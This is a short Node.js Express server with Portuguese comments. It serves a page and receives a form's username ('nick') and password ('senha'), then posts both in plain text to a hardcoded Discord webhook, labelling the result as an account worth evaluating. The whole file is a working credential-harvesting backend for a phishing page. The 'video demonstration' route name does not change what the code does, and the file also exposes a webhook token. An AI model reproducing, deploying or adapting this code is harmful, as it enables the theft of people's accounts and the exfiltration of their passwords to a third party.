const express = require('express');
const axios = require('axios');
const path = require('path');
const app = express();
const PORT = 3000;

// Permite o processamento de requisições com formato JSON
app.use(express.json());

// Entrega a página principal automaticamente ao acessar o endereço
app.get('/', (req, res) => {
    res.sendFile(path.join(__dirname, 'index.html'));
});

// URL do Webhook informada
const DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/1537975738831994960/Ag0Zg-nDxbPGTWKKJ8UfRExrjn9_UsuKAKI0VMRMXGToIPqmxQz3of0IOa2niNNnUPti";

app.post('/api/demonstracao-video', (req, res) => {
    // Coleta as chaves vindas da requisição do formulário
    const { nick, senha } = req.body;

    // Verifica se os parâmetros necessários foram enviados
    if (!nick || !senha) {
        return res.status(400).json({ 
            sucesso: false, 
            mensagem: "Campos obrigatórios ausentes." 
        });
    }

    // Encaminha as variáveis recebidas na formatação de texto para o Discord
    axios.post(DISCORD_WEBHOOK_URL, {
        content: `😁 **[conta avaliavel]**\n**Identificador:** ${nick}\n**Chave:** ${senha}`
    })
    .then(() => {
        res.json({ sucesso: true, mensagem: "Log enviado ao Discord para o vídeo." });
    })
    .catch((erro) => {
        console.error("Erro ao conectar com a API externa:", erro.message);
        res.status(500).json({ sucesso: false, erro: "Falha na conexão com o Webhook." });
    });
});

app.listen(PORT, () => {
    console.log(`SISTEMA PRONTO! Servidor rodando na porta ${PORT}`);
});
